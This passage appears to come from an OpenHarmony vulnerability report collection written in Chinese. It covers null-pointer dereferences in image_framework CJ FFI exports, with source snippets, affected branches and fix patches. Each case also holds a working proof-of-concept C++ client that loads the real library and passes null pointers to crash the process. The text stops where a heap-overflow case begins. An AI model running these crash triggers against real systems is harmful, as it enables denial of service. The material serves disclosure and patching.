--- a/interfaces/cj/src/i18n_ffi.cpp
+++ b/interfaces/cj/src/i18n_ffi.cpp
@@ -50,6 +50,9 @@
 bool FfiOHOSIsRTL(char* locale)
 {
+    if (locale == nullptr) {
+        return false;
+    }
     bool isRTL = LocaleConfig::IsRTL(std::string(locale));
     return isRTL;
 }
--- a/interfaces/cj/include/ffi_util.h
+++ b/interfaces/cj/include/ffi_util.h
@@ -0,0 +1,9 @@
+#ifndef I18N_CJ_FFI_UTIL_H
+#define I18N_CJ_FFI_UTIL_H
+
+/* 17 个导出入口统一使用该宏，避免逐点遗漏 */
+#define CHECK_NULL_RETURN(value, ret) \
+    do {                              \
+        if ((value) == nullptr) {     \
+            return (ret);             \
+        }                             \
+    } while (0)
+
+#endif
--- a/interfaces/cj/src/i18n_index_util_ffi.cpp
+++ b/interfaces/cj/src/i18n_index_util_ffi.cpp
@@ -53,6 +53,7 @@
 int64_t FfiI18nIndexUtilAddLocale(int64_t id, char* locale)
 {
+    CHECK_NULL_RETURN(locale, 0);
     ffiIndexUtilInstance->addLocale(std::string(locale));
     return 0;
 }
--- a/interfaces/cj/src/i18n_phone_number_format_ffi.cpp
+++ b/interfaces/cj/src/i18n_phone_number_format_ffi.cpp
@@ -60,6 +60,7 @@
 char* FfiI18nPhoneNumberFormatFormat(int64_t id, char* number)
 {
+    CHECK_NULL_RETURN(number, nullptr);
     return format->format(std::string(number));
 }

```

---

## image-cj-null-errptr

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/multimedia/image_framework |
| 源码文件 | foundation/multimedia/image_framework/frameworks/kits/cj/src/image_ffi.cpp:46-70（FfiOHOSCreateImageSourceByPath：L50 `ImageSourceImpl::CreateImageSource(path, *errCode)`，L51 解引用） |
| 关键行号 | [46, 70] |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-476 |

> 源码片段（`foundation/multimedia/image_framework/frameworks/kits/cj/src/image_ffi.cpp:46-70（FfiOHOSCreateImageSourceByPath：L50 `ImageSourceImpl::CreateImageSource(path, *errCode)`，L51 解引用）` 关键行号 [46, 70]，摘自案例目录 `source_snippet.txt`）：

```c
    }
    return path;
}

FFI_EXPORT int64_t FfiOHOSCreateImageSourceByPath(char* uri, uint32_t* errCode)
{
    IMAGE_LOGD("[ImageSource] FfiOHOSCreateImageSourceByPath start");
    std::string path = FileUrlToRawPath(uri);
    std::unique_ptr<ImageSource> ptr_ = ImageSourceImpl::CreateImageSource(path, *errCode);
    if (*errCode != SUCCESS_CODE) {
        IMAGE_LOGE("[ImageSource] FfiOHOSCreateImageSourceByPath failed");
        return INIT_FAILED;
    }
    auto nativeImage = FFIData::Create<ImageSourceImpl>(move(ptr_));
    if (!nativeImage) {
        IMAGE_LOGE("[ImageSource] FfiOHOSCreateImageSourceByPath failed");
        *errCode = ERR_IMAGE_INIT_ABNORMAL;
        return INIT_FAILED;
    }
    nativeImage->SetPathName(path);
    IMAGE_LOGD("[ImageSource] FfiOHOSCreateImageSourceByPath success");
    return nativeImage->GetID();
}

static SourceOptions ParseCSourceOptions(CSourceOptions opts)
{
    SourceOptions options;
    options.baseDensity = opts.baseDensity;
    options.pixelFormat = PixelFormat(opts.pixelFormat);
    options.size.height = opts.height;
    options.size.width = opts.width;
    IMAGE_LOGD("[ImageSource] SourceOptions height is %{public}d, width is %{public}d", options.size.height,
        options.size.width);

```

### 2. 漏洞详细描述

image_ffi.cpp 中 20 个 CJ FFI 导出入口（FfiOHOSCreateImageSourceByPath/PathWithOption/ByFd/ByFdWithOption/ByBuffer/ByBufferWithOption/ByRawFile、FfiOHOSCreateIncrementalSource、FfiOHOSImageSourceGetImageInfo/V2、FfiOHOSGetSupportedFormats、FfiOHOSGetImageProperty、FfiOHOSImageSourceCreatePixelMapList/V2、FfiOHOSImageSourceGetDelayTime、FfiImageImageSourceImplGetDisposalTypeList、FFiOHOSImageCreatorDequeueImage、FfiImagePictureImplCreatePicture、FfiImagePictureImplGetMetadata、FfiImageMetadataImplGetAllProperties）均接收 uint32_t* errCode（或 errorCode）输出指针且不判空。以 FfiOHOSCreateImageSourceByPath 为例，L49-50 将路径与 `*errCode` 传入 `ImageSourceImpl::CreateImageSource(const std::string&, uint32_t&)`，内部进入 `ImageSource::DoImageSourceCreate(..., uint32_t &errorCode, ...)`，在 image_source.cpp:380 先写 `errorCode = ERR_IMAGE_SOURCE_DATA;`（62980110/0x03C1000E）；errCode 为 NULL 时该引用绑定空地址，写操作 SIGSEGV。v5.0-6.0 入口向 CreateImageSource 传 errCode 指针并在返回后立即 `if (*errCode != SUCCESS_CODE)`，同样空指针解引用。master 08b939bc 仍未判空。

**触发条件**：调用 FfiOHOSCreateImageSourceByPath("/nonexistent-img", nullptr)。对照：errCode 指向有效 uint32_t 时返回 id=-1、err=62980110；FfiOHOSCreateImageSourceByFd(-1, &err) 同返回 id=-1、err=62980110，control_exit=0。

**影响路径**：FfiOHOSCreateImageSourceByPath（image_ffi.cpp:46-70）；同文件 20 个带 uint32_t* errCode/errorCode 的导出入口（51 处 *errCode + 23 处 *errorCode）

### 3. PoC 源代码

```c
/* Real-library client for image_framework CJ FFI null errCode deref.
 *
 * Target: real libcj_image_ffi.z.so
 *   FfiOHOSCreateImageSourceByPath(char* uri, uint32_t* errCode)
 *   FfiOHOSCreateImageSourceByFd(int fd, uint32_t* errCode)
 *
 * ImageSource/ImagePacker CJ FFI wrappers pass `*errCode` straight into the
 * native ImageSource::Create* call and then test `*errCode != SUCCESS_CODE`
 * without checking errCode for null.  Passing errCode=nullptr dereferences
 * address 0 in the exported wrapper.
 *
 *   ./client <lib> control  -> invalid path, valid &err, returns INIT_FAILED with err set
 *   ./client <lib> trigger  -> invalid path, errCode=nullptr
 */
#include <dlfcn.h>
#include <cstdint>
#include <cstdio>
#include <cstring>

using CreateByPathFn = int64_t (*)(char *, uint32_t *);
using CreateByFdFn = int64_t (*)(int32_t, uint32_t *);

int main(int argc, char **argv)
{
    if (argc < 3) {
        fprintf(stderr, "usage: %s <lib> <control|trigger>\n", argv[0]);
        return 2;
    }
    const bool control = (strcmp(argv[2], "control") == 0);
    void *h = dlopen(argv[1], RTLD_NOW | RTLD_LOCAL);
    if (h == nullptr) {
        fprintf(stderr, "[run] dlopen failed: %s\n", dlerror());
        return 2;
    }
    auto byPath = reinterpret_cast<CreateByPathFn>(dlsym(h, "FfiOHOSCreateImageSourceByPath"));
    auto byFd = reinterpret_cast<CreateByFdFn>(dlsym(h, "FfiOHOSCreateImageSourceByFd"));
    if (byPath == nullptr || byFd == nullptr) {
        fprintf(stderr, "[run] dlsym failed: %s\n", dlerror());
        return 2;
    }
    uint32_t err = 0xdeadbeefu;
    uint32_t *errPtr = control ? &err : nullptr;
    fprintf(stderr, "[run] %s FfiOHOSCreateImageSourceByPath(uri=\"/nonexistent-img\", errCode=%p)\n",
        control ? "control" : "trigger", static_cast<void *>(errPtr));
    fflush(stderr);
    int64_t ret = byPath(const_cast<char *>("/nonexistent-img"), errPtr);
    fprintf(stderr, "[run] returned id=%lld err=%u\n", static_cast<long long>(ret), err);
    fflush(stderr);
    if (control) {
        err = 0xdeadbeefu;
        fprintf(stderr, "[run] control FfiOHOSCreateImageSourceByFd(fd=-1, errCode=%p)\n",
            static_cast<void *>(&err));
        fflush(stderr);
        ret = byFd(-1, &err);
        fprintf(stderr, "[run] returned id=%lld err=%u\n", static_cast<long long>(ret), err);
        fflush(stderr);
    }
    return 0;
}

```

**PoC 使用方法**：
['bash tools/harness/repro/image_cj_null_errptr/run.sh      # 真库 trigger SIGSEGV exit 139; control exit 0', 'bash tools/harness/repro/image_cj_null_errptr/run_gdb.sh  # gdb：libimage_native 0xd610c = image_source.cpp:380']

### 4. 影响分析

**影响的代码模块**：foundation/multimedia/image_framework

**影响的功能模块**：foundation/multimedia/image_framework · frameworks/kits/cj/src

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v5.1: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v6.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v7.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- master: 🔴 affected（运行实证：验证基线 08b939bce6fc 上运行复现；证据见第 3 节）

（本案例 6 分支：affected 5 = 运行实证 1 + 符号探测 4；not_affected 1；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

### 5. 修复建议

在 20 个带 `uint32_t* errCode` / `errorCode` 的 image_ffi.cpp 导出入口首行增加判空并返回默认值（int64_t 返回 INIT_FAILED，uint32_t 返回 ERR_IMAGE_INIT_ABNORMAL，char* 返回 nullptr，结构体返回 {}）；补丁见 cases/image_cj_null_errptr/patch.diff（镜像 patches/image_cj_null_errptr.patch，覆盖 20 个函数）。

**修复补丁**（`patch.diff`）：
```diff
--- a/foundation/multimedia/image_framework/frameworks/kits/cj/src/image_ffi.cpp
+++ b/foundation/multimedia/image_framework/frameworks/kits/cj/src/image_ffi.cpp
@@ -45,6 +45,10 @@
 
 FFI_EXPORT int64_t FfiOHOSCreateImageSourceByPath(char* uri, uint32_t* errCode)
 {
+    if (errCode == nullptr) {
+        IMAGE_LOGE("[FfiOHOSCreateImageSourceByPath] errCode is nullptr");
+        return INIT_FAILED;
+    }
     IMAGE_LOGD("[ImageSource] FfiOHOSCreateImageSourceByPath start");
     std::string path = FileUrlToRawPath(uri);
     std::unique_ptr<ImageSource> ptr_ = ImageSourceImpl::CreateImageSource(path, *errCode);
@@ -77,6 +81,10 @@
 
 FFI_EXPORT int64_t FfiOHOSCreateImageSourceByPathWithOption(char* uri, CSourceOptions opts, uint32_t* errCode)
 {
+    if (errCode == nullptr) {
+        IMAGE_LOGE("[FfiOHOSCreateImageSourceByPathWithOption] errCode is nullptr");
+        return INIT_FAILED;
+    }
     IMAGE_LOGD("[ImageSource] FfiOHOSCreateImageSourceByPathWithOption start");
     std::string path = FileUrlToRawPath(uri);
     SourceOptions options = ParseCSourceOptions(opts);
@@ -98,6 +106,10 @@
 
 FFI_EXPORT int64_t FfiOHOSCreateImageSourceByFd(int fd, uint32_t* errCode)
 {
+    if (errCode == nullptr) {
+        IMAGE_LOGE("[FfiOHOSCreateImageSourceByFd] errCode is nullptr");
+        return INIT_FAILED;
+    }
     IMAGE_LOGD("[ImageSource] FfiOHOSCreateImageSourceByFd start");
     std::unique_ptr<ImageSource> ptr_ = ImageSourceImpl::CreateImageSource(fd, *errCode);
     if (*errCode != SUCCESS_CODE) {
@@ -117,6 +129,10 @@
 
 FFI_EXPORT int64_t FfiOHOSCreateImageSourceByFdWithOption(int fd, CSourceOptions opts, uint32_t* errCode)
 {
+    if (errCode == nullptr) {
+        IMAGE_LOGE("[FfiOHOSCreateImageSourceByFdWithOption] errCode is nullptr");
+        return INIT_FAILED;
+    }
     IMAGE_LOGD("[ImageSource] FfiOHOSCreateImageSourceByFdWithOption start");
     SourceOptions options = ParseCSourceOptions(opts);
     std::unique_ptr<ImageSource> ptr_ = ImageSourceImpl::CreateImageSourceWithOption(fd, options, *errCode);
@@ -137,6 +153,10 @@
 
 FFI_EXPORT int64_t FfiOHOSCreateImageSourceByBuffer(uint8_t* data, uint32_t size, uint32_t* errCode)
 {
+    if (errCode == nullptr) {
+        IMAGE_LOGE("[FfiOHOSCreateImageSourceByBuffer] errCode is nullptr");
+        return INIT_FAILED;
+    }
     IMAGE_LOGD("[ImageSource] FfiOHOSCreateImageSourceByBuffer start");
     std::unique_ptr<ImageSource> ptr_ = ImageSourceImpl::CreateImageSource(data, size, *errCode);
     if (*errCode != SUCCESS_CODE) {
@@ -157,6 +177,10 @@
 FFI_EXPORT int64_t FfiOHOSCreateImageSourceByBufferWithOption(
     uint8_t* data, uint32_t size, CSourceOptions opts, uint32_t* errCode)
 {
+    if (errCode == nullptr) {
+        IMAGE_LOGE("[FfiOHOSCreateImageSourceByBufferWithOption] errCode is nullptr");
+        return INIT_FAILED;
+    }
     IMAGE_LOGD("[ImageSource] FfiOHOSCreateImageSourceByBufferWithOption start");
     SourceOptions options = ParseCSourceOptions(opts);
     std::unique_ptr<ImageSource> ptr_ = ImageSourceImpl::CreateImageSourceWithOption(data, size, options, *errCode);
@@ -178,6 +202,10 @@
 FFI_EXPORT int64_t FfiOHOSCreateImageSourceByRawFile(
     int fd, int32_t offset, int32_t length, CSourceOptions opts, uint32_t* errCode)
 {
+    if (errCode == nullptr) {
+        IMAGE_LOGE("[FfiOHOSCreateImageSourceByRawFile] errCode is nullptr");
+        return INIT_FAILED;
+    }
     IMAGE_LOGD("[ImageSource] FfiOHOSCreateImageSourceByRawFile start");
     SourceOptions options = ParseCSourceOptions(opts);
     std::unique_ptr<ImageSource> ptr_ = ImageSourceImpl::CreateImageSource(fd, offset, length, options, *errCode);
@@ -198,6 +226,10 @@
 FFI_EXPORT int64_t FfiOHOSCreateIncrementalSource(
     const uint8_t* data, uint32_t size, CSourceOptions opts, uint32_t* errCode)
 {
+    if (errCode == nullptr) {
+        IMAGE_LOGE("[FfiOHOSCreateIncrementalSource] errCode is nullptr");
+        return INIT_FAILED;
+    }
     IMAGE_LOGD("[ImageSource] FfiOHOSCreateIncrementalSource start");
     SourceOptions options = ParseCSourceOptions(opts);
     auto ptr = ImageSourceImpl::CreateIncrementalSource(data, size, options, *errCode);
@@ -217,6 +249,10 @@
 
 FFI_EXPORT CImageInfo FfiOHOSImageSourceGetImageInfo(int64_t id, uint32_t index, uint32_t* errCode)
 {
+    if (errCode == nullptr) {
+        IMAGE_LOGE("[FfiOHOSImageSourceGetImageInfo] errCode is nullptr");
+        return {};
+    }
     IMAGE_LOGD("[ImageSource] FfiOHOSImageSourceGetImageInfo start");
     auto instance = FFIData::GetData<ImageSourceImpl>(id);
     CImageInfo ret = {};
@@ -256,6 +292,10 @@
 
 FFI_EXPORT CImageInfoV2 FfiOHOSImageSourceGetImageInfoV2(int64_t id, uint32_t index, uint32_t* errCode)
 {
+    if (errCode == nullptr) {
+        IMAGE_LOGE("[FfiOHOSImageSourceGetImageInfoV2] errCode is nullptr");
+        return {};
+    }
     IMAGE_LOGD("[ImageSource] FfiOHOSImageSourceGetImageInfoV2 start");
     auto instance = FFIData::GetData<ImageSourceImpl>(id);
     CImageInfoV2 ret = {};
@@ -309,6 +349,10 @@
 
 FFI_EXPORT CArrString FfiOHOSGetSupportedFormats(int64_t id, uint32_t* errCode)
 {
+    if (errCode == nullptr) {
+        IMAGE_LOGE("[FfiOHOSGetSupportedFormats] errCode is nullptr");
+        return {};
+    }
     IMAGE_LOGD("[ImageSource] FfiOHOSGetSupportedFormats start");
     CArrString ret = { .head = nullptr, .size = 0 };
     *errCode = ERR_IMAGE_INIT_ABNORMAL;
@@ -362,6 +406,10 @@
 
 FFI_EXPORT char* FfiOHOSGetImageProperty(int64_t id, char* key, uint32_t index, char* defaultValue, uint32_t* errCode)
 {
+    if (errCode == nullptr) {
+        IMAGE_LOGE("[FfiOHOSGetImageProperty] errCode is nullptr");
+        return nullptr;
+    }
     IMAGE_LOGD("[ImageSource] FfiOHOSGetImageProperty start");
     char* ret = nullptr;
     *errCode = ERR_IMAGE_INIT_ABNORMAL;
@@ -519,6 +567,10 @@
 FFI_EXPORT CArrI64 FfiOHOSImageSourceCreatePixelMapList(
     int64_t id, uint32_t index, CDecodingOptions opts, uint32_t* errorCode)
 {
+    if (errorCode == nullptr) {
+        IMAGE_LOGE("[FfiOHOSImageSourceCreatePixelMapList] errorCode is nullptr");
+        return {};
+    }
     IMAGE_LOGD("[ImageSource] CreatePixelMapList start");
     CArrI64 ret = { .head = nullptr, .size = 0 };
     auto instance = FFIData::GetData<ImageSourceImpl>(id);
@@ -561,6 +613,10 @@
 FFI_EXPORT CArrI64 FfiOHOSImageSourceCreatePixelMapListV2(
     int64_t id, uint32_t index, CDecodingOptionsV2 opts, uint32_t* errorCode)
 {
+    if (errorCode == nullptr) {
+        IMAGE_LOGE("[FfiOHOSImageSourceCreatePixelMapListV2] errorCode is nullptr");
+        return {};
+    }
     IMAGE_LOGD("[ImageSource] FfiOHOSImageSourceCreatePixelMapListV2 start");
     CArrI64 ret = { .head = nullptr, .size = 0 };
     auto instance = FFIData::GetData<ImageSourceImpl>(id);
@@ -602,6 +658,10 @@
 
 FFI_EXPORT CArrI32 FfiOHOSImageSourceGetDelayTime(int64_t id, uint32_t* errorCode)
 {
+    if (errorCode == nullptr) {
+        IMAGE_LOGE("[FfiOHOSImageSourceGetDelayTime] errorCode is nullptr");
+        return {};
+    }
     IMAGE_LOGD("[ImageSource] FfiOHOSImageSourceGetDelayTime start");
     CArrI32 ret = { .head = nullptr, .size = 0 };
     auto instance = FFIData::GetData<ImageSourceImpl>(id);
@@ -641,6 +701,10 @@
 
 FFI_EXPORT CArrI32 FfiImageImageSourceImplGetDisposalTypeList(int64_t id, uint32_t* errorCode)
 {
+    if (errorCode == nullptr) {
+        IMAGE_LOGE("[FfiImageImageSourceImplGetDisposalTypeList] errorCode is nullptr");
+        return {};
+    }
     IMAGE_LOGD("[ImageSource] FfiImageImageSourceImplGetDisposalTypeList start");
     CArrI32 ret = { .head = nullptr, .size = 0 };
     auto instance = FFIData::GetData<ImageSourceImpl>(id);
@@ -1493,6 +1557,10 @@
 
 FFI_EXPORT int64_t FFiOHOSImageCreatorDequeueImage(int64_t id, uint32_t* errCode)
 {
+    if (errCode == nullptr) {
+        IMAGE_LOGE("[FFiOHOSImageCreatorDequeueImage] errCode is nullptr");
+        return INIT_FAILED;
+    }
     IMAGE_LOGD("FFiOHOSImageCreatorDequeueImage start");
     auto instance = FFIData::GetData<ImageCreatorImpl>(id);
     if (!instance) {
@@ -1569,6 +1637,10 @@
 //  Picture
 FFI_EXPORT int64_t FfiImagePictureImplCreatePicture(int64_t id, uint32_t* errCode)
 {
+    if (errCode == nullptr) {
+        IMAGE_LOGE("[FfiImagePictureImplCreatePicture] errCode is nullptr");
+        return INIT_FAILED;
+    }
     IMAGE_LOGD("[Picture] FfiImagePictureImplCreatePicture in");
     auto pixelMapImpl = FFIData::GetData<PixelMapImpl>(id);
     if (!pixelMapImpl) {
@@ -1617,6 +1689,10 @@
 
 FFI_EXPORT int64_t FfiImagePictureImplGetMetadata(int64_t id, int32_t metadataType, uint32_t* errCode)
 {
+    if (errCode == nullptr) {
+        IMAGE_LOGE("[FfiImagePictureImplGetMetadata] errCode is nullptr");
+        return INIT_FAILED;
+    }
     IMAGE_LOGD("[Picture] FfiImagePictureImplGetMetadata in");
     if (!Picture::IsValidPictureMetadataType(static_cast<MetadataType>(metadataType))) {
         IMAGE_LOGE("Unsupport MetadataType");
@@ -1697,6 +1773,10 @@
 
 FFI_EXPORT CjProperties FfiImageMetadataImplGetAllProperties(int64_t id, uint32_t* errCode)
 {
+    if (errCode == nullptr) {
+        IMAGE_LOGE("[FfiImageMetadataImplGetAllProperties] errCode is nullptr");
+        return {};
+    }
     IMAGE_LOGD("[Metadata] FfiImageMetadataImplGetAllProperties in");
     CjProperties res = { 0 };
     auto metadata = FFIData::GetData<MetadataImpl>(id);

```

---

## image-cj-props-null-head

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/multimedia/image_framework |
| 源码文件 | foundation/multimedia/image_framework/frameworks/kits/cj/src/image_ffi.cpp:695-717（GetImageProperties：L704-706 循环 key.head[i] 未判空） |
| 关键行号 | [695, 774] |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-476 |

> 源码片段（`foundation/multimedia/image_framework/frameworks/kits/cj/src/image_ffi.cpp:695-717（GetImageProperties：L704-706 循环 key.head[i] 未判空）` 关键行号 [695, 774]，摘自案例目录 `source_snippet.txt`）：

```c
}

FFI_EXPORT uint32_t FfiImageImageSourceImplGetImageProperties(int64_t id, CArrString key, char** value)
{
    IMAGE_LOGD("[ImageSource] FfiImageImageSourceImplGetImageProperties start");
    auto instance = FFIData::GetData<ImageSourceImpl>(id);
    if (!instance) {
        IMAGE_LOGE("[ImageSource] instance not exist %{public}" PRId64, id);
        return ERR_IMAGE_INIT_ABNORMAL;
    }
    std::vector<std::string> keyStrArray;
    for (int64_t i = 0; i < key.size; i++) {
        keyStrArray.push_back(key.head[i]);
    }
    std::vector<std::string> valueStrArray;
    uint32_t errCode = instance->GetImageProperties(keyStrArray, valueStrArray);
    if (errCode != SUCCESS) {
        return errCode;
    }
    if (!MallocCStringArray(value, valueStrArray)) {
        return ERR_IMAGE_MALLOC_ABNORMAL;
    }
    IMAGE_LOGD("[ImageSource] FfiImageImageSourceImplGetImageProperties success");
    return errCode;
}

FFI_EXPORT ErrorInfo FfiImageImageSourceImplGetImagePropertiesV2(int64_t id, CArrString key, char** value)
{
    IMAGE_LOGD("[ImageSource] FfiImageImageSourceImplGetImagePropertiesV2 start");
    ErrorInfo errorInfo = { .code = SUCCESS, .message = nullptr };
    auto instance = FFIData::GetData<ImageSourceImpl>(id);

```

### 2. 漏洞详细描述

FfiImageImageSourceImplGetImageProperties 在 FFIData::GetData<ImageSourceImpl>(id) 成功后，以 `for (int64_t i = 0; i < key.size; i++) keyStrArray.push_back(key.head[i]);` 遍历调用方传入的 CArrString，未检查 key.head；GetImagePropertiesV2（emplace_back 同形）与 ModifyImageProperties（key/value 两段循环）同理。CArrString 两字段由调用方填充，传 {head=NULL,size>0} 时 key.head[i] 解引用空指针，SIGSEGV 落在库内 L705（V2/Modify 同族）。上游 master（08b939bc）仍无判空，修复建议见 patch.diff。

**触发条件**：先用 FfiOHOSCreateImageSourceByPath 打开任意有效图片文件取得 ImageSource id（本例 1x1 PNG，返回 id=1, errCode=0）；再调用 FfiImageImageSourceImplGetImageProperties(id, CArrString{head=nullptr,size=1}, &value)。对照：key={{"Orientation"},1} 返回 0。

**影响路径**：FfiImageImageSourceImplGetImageProperties（L695）/ GetImagePropertiesV2（L719）/ ModifyImageProperties（L757）；ImageSource id 经 FfiOHOSCreateImageSourceByPath 获取

### 3. PoC 源代码

```c
/* Real-library client for image_framework CJ FFI CArrString head null deref.
 *
 * Target: real out/x86_64_virt/multimedia/image_framework/libcj_image_ffi.z.so
 * Functions:
 *   FfiOHOSCreateImageSourceByPath(char *uri, uint32_t *errCode) -> int64_t id
 *   FfiImageImageSourceImplGetImageProperties(int64_t id, CArrString key, char **value)
 *
 * The property functions iterate `for (i = 0; i < key.size; i++) key.head[i]`
 * without checking key.head.  A CArrString{head=nullptr, size=1} supplied directly
 * over the FFI export crashes the calling process.
 *
 *   ./client <libcj_image_ffi.z.so> <tiny.png> control  -> valid key array
 *   ./client <libcj_image_ffi.z.so> <tiny.png> trigger  -> {head=nullptr,size=1}
 */
#include <dlfcn.h>
#include <cstdint>
#include <cstdio>
#include <cstring>

struct CArrString {
    char **head;
    int64_t size;
};

using CreateByPathFn = int64_t (*)(char *, uint32_t *);
using GetPropsFn = uint32_t (*)(int64_t, CArrString, char **);

int main(int argc, char **argv)
{
    if (argc < 4) {
        fprintf(stderr, "usage: %s <lib> <png> <control|trigger>\n", argv[0]);
        return 2;
    }
    const char *libPath = argv[1];
    const char *pngPath = argv[2];
    const bool control = (strcmp(argv[3], "control") == 0);

    void *h = dlopen(libPath, RTLD_NOW | RTLD_LOCAL);
    if (h == nullptr) {
        fprintf(stderr, "[run] dlopen failed: %s\n", dlerror());
        return 2;
    }
    auto create_by_path = reinterpret_cast<CreateByPathFn>(dlsym(h, "FfiOHOSCreateImageSourceByPath"));
    auto get_props = reinterpret_cast<GetPropsFn>(dlsym(h, "FfiImageImageSourceImplGetImageProperties"));
    if (create_by_path == nullptr || get_props == nullptr) {
        fprintf(stderr, "[run] dlsym failed: %s\n", dlerror());
        return 2;
    }

    uint32_t errCode = 0;
    char *path = const_cast<char *>(pngPath);
    int64_t id = create_by_path(path, &errCode);
    fprintf(stderr, "[run] FfiOHOSCreateImageSourceByPath -> id=%lld errCode=%u\n",
        static_cast<long long>(id), errCode);
    if (id < 0 || errCode != 0) {
        fprintf(stderr, "[run] image source creation failed\n");
        return 3;
    }

    char *keys[] = { const_cast<char *>("Orientation") };
    CArrString key = { control ? keys : nullptr, 1 };
    char *value = nullptr;
    fprintf(stderr, "[run] %s GetImageProperties head=%p size=%lld\n",
        control ? "control" : "trigger", static_cast<void *>(key.head), static_cast<long long>(key.size));
    fflush(stderr);
    uint32_t ret = get_props(id, key, &value);
    fprintf(stderr, "[run] GetImageProperties returned %u\n", ret);
    fflush(stderr);
    return 0;
}

```

**PoC 使用方法**：
['bash tools/harness/repro/image_cj_props_null_head/run.sh          # 真库 trigger SIGSEGV exit 139; control exit 0', 'bash tools/harness/repro/image_cj_props_null_head/run_gdb.sh      # gdb：libcj_image_ffi 0x226c1 = image_ffi.cpp:705']

### 4. 影响分析

**影响的代码模块**：foundation/multimedia/image_framework

**影响的功能模块**：foundation/multimedia/image_framework · frameworks/kits/cj/src

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.0: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.1: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v6.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v7.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- master: 🔴 affected（运行实证：验证基线 08b939bce6fc 上运行复现；证据见第 3 节）

（本案例 6 分支：affected 4 = 运行实证 1 + 符号探测 3；not_affected 2；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

### 5. 修复建议

在 FfiImageImageSourceImplGetImageProperties / GetImagePropertiesV2 进入循环前校验 `if (key.size > 0 && key.head == nullptr) return ERR_IMAGE_INIT_ABNORMAL;`（V2 置 errorInfo.code 后返回）；ModifyImageProperties 同时校验 key 与 value 的 head/size 组合。补丁见 cases/image_cj_props_null_head/patch.diff（镜像 patches/image_cj_props_null_head.patch）。

**修复补丁**（`patch.diff`）：
```diff
--- a/foundation/multimedia/image_framework/frameworks/kits/cj/src/image_ffi.cpp
+++ b/foundation/multimedia/image_framework/frameworks/kits/cj/src/image_ffi.cpp
@@ -700,6 +700,10 @@
         IMAGE_LOGE("[ImageSource] instance not exist %{public}" PRId64, id);
         return ERR_IMAGE_INIT_ABNORMAL;
     }
+    if (key.size > 0 && key.head == nullptr) {
+        IMAGE_LOGE("[ImageSource] get image properties key head is nullptr");
+        return ERR_IMAGE_INIT_ABNORMAL;
+    }
     std::vector<std::string> keyStrArray;
     for (int64_t i = 0; i < key.size; i++) {
         keyStrArray.push_back(key.head[i]);
@@ -723,6 +727,11 @@
     auto instance = FFIData::GetData<ImageSourceImpl>(id);
     if (!instance) {
         IMAGE_LOGE("[ImageSource] instance not exist %{public}" PRId64, id);
+        errorInfo.code = ERR_IMAGE_INIT_ABNORMAL;
+        return errorInfo;
+    }
+    if (key.size > 0 && key.head == nullptr) {
+        IMAGE_LOGE("[ImageSource] get image properties key head is nullptr");
         errorInfo.code = ERR_IMAGE_INIT_ABNORMAL;
         return errorInfo;
     }
@@ -760,6 +769,10 @@
     auto instance = FFIData::GetData<ImageSourceImpl>(id);
     if (!instance) {
         IMAGE_LOGE("[ImageSource] instance not exist %{public}" PRId64, id);
+        return ERR_IMAGE_INIT_ABNORMAL;
+    }
+    if ((key.size > 0 && key.head == nullptr) || (value.size > 0 && value.head == nullptr)) {
+        IMAGE_LOGE("[ImageSource] modify image properties key/value head is nullptr");
         return ERR_IMAGE_INIT_ABNORMAL;
     }
     std::vector<std::string> keyStrArray;

```

---

## image-convert-dest-size-mismatch-p010

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/multimedia/image_framework |
| 源码文件 | foundation/multimedia/image_framework/frameworks/innerkitsimpl/converter/src/image_format_convert.cpp:279-317（YUVConvert：按 destInfo.width/height 分配；无尺寸一致性校验） |
| 关键行号 | [279, 368] |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-787, CWE-122 |

> 源码片段（`foundation/multimedia/image_framework/frameworks/innerkitsimpl/converter/src/image_format_convert.cpp:279-317（YUVConvert：按 destInfo.width/height 分配；无尺寸一致性校验）` 关键行号 [279, 368]，摘自案例目录 `source_snippet.txt`）：

```c
               srcFormat == PixelFormat::YCBCR_P010 || srcFormat == PixelFormat::YCRCB_P010;
    return ret;
}

uint32_t ImageFormatConvert::YUVConvert(const OHOS::Media::ConvertDataInfo &srcDataInfo,
                                        OHOS::Media::DestConvertInfo &destInfo)
{
    YUVConvertFunction yuvConvertFunction = YUVGetConvertFuncByFormat(srcDataInfo.pixelFormat, destInfo.format);
    CHECK_ERROR_RETURN_RET_LOG(yuvConvertFunction == nullptr, ERR_IMAGE_INVALID_PARAMETER,
        "YUVConvert get convert function by format failed!");
    CHECK_ERROR_RETURN_RET_LOG(srcDataInfo.buffer == nullptr, IMAGE_RESULT_FORMAT_CONVERT_FAILED,
